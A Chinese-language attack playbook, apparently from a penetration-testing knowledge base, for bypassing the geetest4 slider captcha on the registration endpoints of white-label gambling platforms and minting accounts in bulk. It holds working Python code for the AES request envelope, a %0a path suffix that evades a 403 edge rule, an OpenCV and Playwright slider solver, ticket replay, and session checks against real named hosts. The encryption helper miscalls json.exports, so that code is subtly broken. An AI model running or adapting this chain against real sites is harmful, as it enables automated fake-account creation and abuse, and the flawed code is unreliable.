# WG-lobby 白标资金盘（siteCode 1150 / 1751 / 1579 / 30086）注册 1124 geetest4 滑块绕过 → 无限铸号

适用：WG-lobby 系白标盘 `/hall/api` 网关（Go BFF + siteCode 白标 + rolldown/Vite SPA + AES-128-CBC 信封）。
本文实测租户：**1150**（CNY）、**1751**（CNY，cloudfront）、**1579**（USDT，task#14 / finding_id=1211）、
**30086**（USDT，task#1 / finding_id=16，72.com，入口 `https://hngfhnfg.bghbg.com`）。
四者 captcha_id 均为 `cff289689d0273ca771b5c1ef63dc8db`，101 / 3316 等 1124 门租户亦通用同一求解器。

> 与 id=655 区分：那条走的是 **登录** 1124→1011；本条走 **注册** 1124→真正建号。
> 与 id=647 区分：647 是「该户注册无验证码」；本条是「注册要 geetest4，但可自动化通过」。

---

## 0. 信封、头与环境（照抄即可）

| 项 | 值 |
|---|---|
| 请求头 | `siteCode: <租户号>`、`currency: <该户币种>`、`device: <任意 uuid>`、`x-version: 9`、`devicetype: 3`、`platformType: 5`、`x-data-mode: chipher`、`token: <匿名 getSysInfo 的公开 staticToken>` |
| staticToken | `GET /hall/api/gohal/getSysInfo?now=1&os_type=2&platformType=5&language=zh-CN`（仅需 siteCode 头）→ `data.token`（平台级共享，非用户凭据） |
| 信封 | AES-128-CBC，IV=`5421698523412578`，key=`md5(staticToken + md5hex(staticToken))[2:18]` |
| 填充 | 请求 PKCS7/ZeroPadding 均可，响应可能带 `\x00`，解码后 `rstrip(b"\x00")` |
| 代理 | 必须直连语义：`requests` 用 `Session().trust_env=False`，`curl --noproxy '*'`；否则代理页会造出假 200 |
| 滑块 | python3 + playwright(chromium) + numpy/opencv；**headed + xvfb**（headless 易被 geetest 环境风控拒），复用 id=655 的 `gap.py`（alpha 掩膜 × 边缘能量）；更稳的 cv2 Canny 版见 §9 |

```python
import json, base64, hashlib, uuid, requests
from Crypto.Cipher import AES
requests.packages.urllib3.disable_warnings()

IV  = b"5421698523412578"
STATIC = "<getSysInfo 返回的 data.token>"
K1  = hashlib.md5((STATIC + hashlib.md5(STATIC.encode()).hexdigest()).encode()).hexdigest()[2:18]
DEV = "c7f2a1b3-9d44-4e21-8a67-1fb0d2c3e4f5"
HOST, SC, CUR = "https://<tenant-host>", "<siteCode>", "<CUR>"

S = requests.Session(); S.trust_env = False

def enc(obj, key=K1):
    d = json.exports(obj, ensure_ascii=False, separators=(',', ':')).encode()
    p = 16 - len(d) % 16; d += bytes([p]) * p
    return base64.b64encode(AES.new(key.encode(), AES.MODE_CBC, IV).encrypt(d)).decode()

def dec(b, key=K1):
    if isinstance(b, bytes): b = b.decode(errors="ignore")
    t = (b or "").strip()
    if not t or t[0] == "{": return None
    raw = base64.b64decode(t + "=" * ((4 - len(t) % 4) % 4))
    if not raw or len(raw) % 16: return None
    pt = AES.new(key.encode(), AES.MODE_CBC, IV).decrypt(raw)
    return pt.rstrip(b"\x00").decode("utf-8", "replace")

HDR = {"siteCode": SC, "currency": CUR, "device": DEV, "x-version": "9",
       "devicetype": "3", "platformType": "5", "language": "en-US",
       "Content-Type": "text/plain", "Accept": "*/*",
       "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                     "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
       "x-data-mode": "chipher", "token": STATIC}

def call(path, body=None, extra=None):
    h = dict(HDR);  h.update(extra or {})
    r = S.post(HOST + path, headers=h,
               data=enc(body) if body is not None else None, verify=False, timeout=25)
    out = {"http": r.status_code, "len": len(r.content)}
    try:
        j = json.loads(r.text)
    except Exception:
        p = dec(r.text); j = json.loads(p) if p and p.lstrip().startswith("{") else None
    if isinstance(j, dict):
        out.update(code=j.get("code"), errorCode=j.get("errorCode"),
                   msg=j.get("msg"), data=j.get("data"))
    else:
        out["raw"] = r.text[:200]
    return out
```

---

## 1. 判型：注册门到底是不是 1124

先确认该租户注册要人机验证（`getSysInfo.data.register_validate_mode == 5`）。
**关键坑：getSysInfo 里下发的 `geetest_captcha_id`（如 `62c528ea…`）是失真值，真实 captcha_id 只在 1124 回包的 `msg` 里。**

```python
body = {
  "domain": HOST, "clientType": 5, "jpush_id": "",
  "loginId": str(uuid.uuid4()),                      # 每次铸号换新
  "deviceHash": hashlib.md5(DEV.encode()).hexdigest(),
  "os_type": 4, "deviceOsType": 4, "deviceModel": "PC",
  "platformType": "1001", "operationId": 0, "pkgId": 1, "fromClub": 2,
  "token": STATIC, "version": 8, "registerType": 1,
  "platformId": "zz" + SC + uuid.uuid4().hex[:6],     # 每次铸号换新
  "passwd": "<自己定的合规口令，字母+数字>", "currency": CUR
}
o = call("/hall/api/member/register%0a", body)
# 期望：HTTP200 {"code":1124,"errorCode":41001124,"msg":"cff289689d0273ca771b5c1ef63dc8db"}
```

- 路径 **必须带尾部 `%0A`**：精确路径会被边缘「POST+敏感路径」规则拦成 403/13B（见 id=636）。
- 回 1124 且 `msg` 是 32 位 hex → 该 32 位串就是 captcha_id。
- 若直接回 `code=1` → 该租户注册不设验证码（见 id=647），本条不需要走滑块。

---

## 2. 自动过滑块（geetest4 slide）

复用 id=655 的做法（load 取题 → 缺口定位 → Playwright 拖拽 → `getValidate()`），要点：

- SDK 初始化：`initGeetest4({captchaId:<msg 里的 captcha_id>, product:'bind', language:'en'})`；
- `onSuccess` 里取 `captcha.getValidate()` → `{lot_number, captcha_output, pass_token, gen_time, captcha_id}`；
- 成功判据：页面 tips 出现 `You beat N% of users`（1579 实测 "5.8 s. You beat 22% of users"），五元组齐全；
- 1579 缺口定位细节：`/load` 取 bg+slice 后，alpha 掩膜 + hole 中值模糊定位，首轮 **X=215、dist=201.21px**；
- 30086 更稳的定位法（Canny 轮廓模板）见 §9；
- 必须 headed + xvfb：headless 跑会因环境指纹被 geetest 风控拒（浏览器环境检查不通过则不返回可提交票据）。

---

## 3. 提交站点侧校验：validate/v4（只认 referer，不绑 challenge/loginId）

```python
v = validate_dict        # 上一步 getValidate() 的返回
packed = {
  "lot_number":     v["lot_number"],
  "captcha_output": v["captcha_output"],
  "pass_token":     v["pass_token"],
  "gen_time":       str(v["gen_time"]),
  "captcha_id":     v["captcha_id"],          # cff28968…
  "mode":           0,
  "account":        v["lot_number"],          # 账号槽填 lot_number（不作客户端绑定）
  "referer":        HOST + "/",               # 必须逐字等于站点根
}
ov = call("/hall/api/member/geetest/validate/v4", packed, extra={"deviceModel": "Chrome"})
# 期望：HTTP200 {"code":1,"msg":"返回成功"}
```

判据：`code == 1` 才算这张票对「当前 device/站点」生效。空票/伪票/重复票 → `code=405 二次验证失败`
（正说明服务端是真校验，不是只看字段存在）。同一四元组重发 → 也会被一次性消费掉。
服务端**不校验** validate 与第 1 步 challenge、loginId、原始客户端的绑定关系。
30086 实测：票据在浏览器（Playwright）内取得、改由 python 侧 requests 提交仍 code=1 —— 直接证明无 device/loginId/challenge 绑定。

---

## 4. 命中：原样重放同一条 register%0a → 真实会员会话

```python
o2 = call("/hall/api/member/register%0a", body)   # body 与第 1 步完全相同（同 loginId/同 device）
# 期望：{"code":1,"data":{"userId":<数字>,"userInfos":{"session_key":"<会话>","jwt_token":"…","account_type":2}}}
```

- `1124 → code=1 + userId/session_key` 即证明注册人机验证门被完整绕过，且真的建出了会员。
- 必须**尽快**重放（票据有效期短，1579 实测 <2s 最稳；30086 实测 1.072s 仍有效），且 `device` 与取票时一致。
- 服务端对手机号/实名无要求：四个租户均已实测不带手机号/realName 也能建号。
- 证真：同一 `platformId` 再发一次 → `{"code":1013,"msg":"用户名已存在"}`，说明真实落库。

---

## 5. 会话可用性确认（必做，防止「假成功」）

拿到 `session_key` + `userId` 后换一套信封（**key 变为 `md5(session_key + uid)[:16]`**，IV 不变），头加
`token=session_key`、`x-object-id={"uid":"<uid>"}`：

| 端点 | guest 基线 | 正式会员 |
|---|---|---|
| `member/user/info` / `member/v2/user/info` | — | code=1，`data.basic.accountType=2` |
| `gameCenter/gold` | — | code=1（新号余额基线 0） |
| `member/user/security/status` | 2006 | code=1 |
| `finance/pay/payListV5` | 41050 | code=1，回钱包 signKey |
| `finance/.../withdrawInfoV3` | — | code=1（全量资金下发链路验证风控参数） |
| `finance/payTypeV4`（1751 户） | 41050 | code=1，出 payKind=100 真实通道 |

「41050/2006 → code=1」的身份位移是「正式会员身份已到手」的硬证据，比只看 register 回 code=1 更抗假成功。
新号余额基线为 0、无发奖位移，属正常。

---

## 6. 失败原因对照

| 现象 | 原因 |
|---|---|
| 精确路径 403 / 13B | 漏了 `%0A` 后缀，或被客户端归一化掉 |
| validate/v4 回 405「二次验证失败」 | referer 不是逐字站点根；或四元组已被用过；或 lot_number 与 challenge 不配套 |
| validate/v4 回 code≠1 | 滑块未真正 success、取的不是 `getValidate()` 五元组 |
| 重放 register 仍 1124 | validate 未生效（先确认 code=1）；或重放用了不同 device/loginId；或间隔过久票据过期 |
| 滑块反复失败/不与交互 | headless 被环境风控拒；改 headed + xvfb，重取图重算缺口 |
| 滑块缺口总偏 ~8px → fail | 用带边缘的 NCC 直接匹配 bg；改用 §9 的 alpha 掩膜轮廓 Canny 模板 |
| 回包解密乱码 / code 异常 | 信封 key 不是该租户 staticToken 派生（别硬编码他租户 key） |
| HTTP200 但内容是代理页 | 走了系统代理，`trust_env=False` / `--noproxy '*'` |
| `1013 用户名已存在` | 上一发其实已成功，是证真信号，不是失败 |

---

## 7. 批量铸号与边界

- 批量：每次更换 `loginId`、`platformId`（`device` 可复用），重复 1→4；约 15~25s/号。
- 同 captcha_id 的 101/1150/1751/3316/1579/30086 等 1124 门型可直接复用同一滑块自动化，无需新求解器。
- 性质是「验证码可被自动化正常满足 + 服务端缺绑定校验」，不是破解滑块算法。
- 该手法只解决「批量建号」；后续资金动作另见同族条目（资金下发链路验证地址绑定、转账存款、payListV5 signKey）。
- 合规边界：铸号会写库、留痕；批量前先确认授权范围，≤2 req/s，不做资金写操作。

---

## 8. 第三租户复测：siteCode=1579 / USDT（2026-11-13，finding_id=1211）

**结论：与第 0~7 节完全同一条链，只换 host / siteCode / currency。**

| 项 | 1579 实测值 |
|---|---|
| 网关 | `https://76ki0-8k7-0ktr0-kfw3.sdwuydnykgbertfgyhdjs.com`（task#14 入口 ELB:12478 的同租户落地域） |
| 头 | `siteCode: 1579`、`currency: USDT`、`x-data-mode: chipher`、`token: <getSysInfo 公开 staticToken>` |
| 注册体差异 | `registerType: 0`、`agent_type: 2`、`agent_code: "452206003"`（取自入口 URL `?id=`）、`os_type: 4`、`deviceOsType: 4`（int） |
| 基线 | 精确路径 `POST /hall/api/member/register` → HTTP 403 / 13B `403 forbidden` |
| 绕过 | `register%0a` 体 `{}` → HTTP 200 `{"errorCode":41002006,"code":2006,"msg":"loginId is a required field"}` |
| 1124 | 字段齐全后 → `{"code":1124,"errorCode":41001124,"msg":"cff289689d0273ca771b5c1ef63dc8db"}` |
| 滑块 | Playwright headed/xvfb，alpha 掩膜定缺口 X=215、dist=201.21px → tips `5.8 s. You beat 22% of users` |
| validate | `POST /hall/api/member/geetest/validate/v4` → `{"code":1,"msg":"返回成功"}` |
| 重放 | 同体重放 `register%0a` → HTTP 200 / 4012B `{"code":1,"data":{"userId":100577824,"userInfos":{"session_key":"<REDACTED>","jwt_token":"<REDACTED>","account_type":2,"platfromid":"zzv1579…"}}}` |
| 会话校验 | `security/status` 2006→code=1；`payListV5` 41050→code=1 并回 signKey；`withdrawInfoV3` code=1 / 34624B；`gameCenter/gold` code=1 |

同型先例（同租户其它 task）：uid=411240511 已由 agent/promote 链铸出（见 id=786 系列）。
产物目录 `/opt/artex/data/tasks/14/i45480/`（probe1.py / probe4.py / reg1579.py / slide1579.py / gap.py / sess1579.py / sysinfo1579.json）。

---

## 9. 第四实例：siteCode=30086 / 72.com（USDT，2026-11-18 task#1 / finding_id=16）

入口 `https://hngfhnfg.bghbg.com`（前端展示域 72vip1.com）。**同一条链，零新增端点。**

### 9.1 定标与信封

```http
GET /hall/api/gohal/getSysInfo?os_type=4 HTTP/1.1
Host: hngfhnfg.bghbg.com
siteCode: 30086
currency: USDT
language: zh
platformType: 5
```
→ HTTP 200 / 8984B `{"code":1,"data":{"token":"b2e3d672-9d88-47a7-81b4-9d7ffc62054f",…}}`
k1 = `46233ef7d5e864a0`（`md5(token+md5hex(token))[2:18]`），IV 仍 `5421698523412578`。

### 9.2 注册体（本户字段）

```json
{"domain":"72vip1.com","clientType":5,"os_type":4,"deviceOsType":4,"deviceModel":"PC",
 "platformType":"1001","pkgId":1,"fromClub":2,"registerType":1,
 "loginId":"<uuid>","platformId":"zz30086<6hex>","passwd":"<强口令>",
 "currency":"USDT","token":"<staticToken>"}
```
`POST /hall/api/member/register%0a`（`x-data-mode: chipher`、`Content-Type: text/plain`）
→ HTTP 200 / 94B `{"code":1124,"errorCode":41001124,"msg":"cff289689d0273ca771b5c1ef63dc8db"}`
（响应头 `X-Env-Go-Biz-Member-Center-V2: 0`）

### 9.3 缺口求解：cv2 Canny 轮廓模板（比 alpha 中值模糊更抗偏）

本户实测把缺口求解写成可自检的两信号融合，显著降低「拖偏 8px → fail」：

1. 拦 `gcaptcha4.geetest.com/load?` 取 `data.bg / data.slice / data.ypos`。
   **必须与 DOM `.geetest_bg` 的 `backgroundImage` 路径严格一致**（缓存/尺寸不同会拿到不同挑战图，算出的 x 必然错）。
2. 以 `slice` 的 alpha 掩膜轮廓 Canny 边缘为模板，对 `dilate(Canny(bg))` 做 `cv2.matchTemplate(..., TM_CCORR_NORMED)`；
   搜索行**锁定在 `ypos±2`**（极验给的 y，别全图搜）。
3. 再与 NCC 相关峰、暗度（缺口区偏暗）模板两路结果**融合**取 gap_x；两路一致性作为自检（不一致则重取图）。
   实测教训：单用带边缘的 NCC 直接匹 `bg` 会系统性拖偏约 8px，导致拖动后 verify 失败。
4. 拖动：在 `.geetest_btn` 上按下 → 小位移自校准 → 30~45 步缓入缓出 + 过冲回拉轨迹 → 位移 `gap_x * (bgEl.width/原图宽)` → 释放。
5. 判据：`gcaptcha4 /verify` → `{"status":"success","data":{"result":"success","fail_count":0,"seccode":{"lot_number":"…","pass_token":"…","gen_time":"…","captcha_output":"…"}}}`

### 9.4 票据提交（python 侧，浏览器内取的票）

```http
POST /hall/api/member/geetest/validate/v4 HTTP/1.1
siteCode: 30086 | currency: USDT | x-data-mode: chipher | deviceModel: Chrome
body = chipher({"lot_number":"…","captcha_output":"…","pass_token":"…","gen_time":"…",
                "captcha_id":"cff289689d0273ca771b5c1ef63dc8db","mode":0,
                "account":"<lot_number>","referer":"https://hngfhnfg.bghbg.com/"})
```
→ HTTP 200 / 88B `{"code":1,"msg":"返回成功"}`
（票据在 Playwright 内取得、由 requests 提交即通过 ⇒ 服务端不绑 device/loginId/challenge）

### 9.5 重放建号 + 会话验活

1.072s 后**原样重放** 9.2 的同一条 `register%0a` →
HTTP 200 / 3884B
```json
{"code":1,"data":{"userId":826240943,"userInfos":{
  "session_key":"<REDACTED>","jwt_token":"<REDACTED>",
  "account_type":2,"platfromid":"zz30086a0d16f"}}}
```
验活（key=`md5(session_key+uid)[:16]`、`token=session_key`、`x-object-id={"uid":"826240943"}`）：

| 端点 | guest 基线 | 本号 |
|---|---|---|
| `POST /hall/api/member/v2/user/info` | — | 200/300B `data.basic={"username":"zz30086a0d16f","accountType":2}` |
| `POST /hall/api/member/user/security/status` | 2006 | code=1 |
| `POST /hall/api/finance/pay/payListV5` | 41050 | code=1，`X-Env-Go-Biz-Finance-Center: 0`，回 `signKey` |

### 9.6 边界

仅铸 1 个自用测试号（另一轮疑似免验证窗口可能误建 1 号，未取 uid），无资金写操作，未改任何线上配置。
产物：`/opt/artex/data/tasks/1/i457/`（gw.py / gap_final.py / solve.js / reg_solve.py / result.json / solve_out_d1.json）。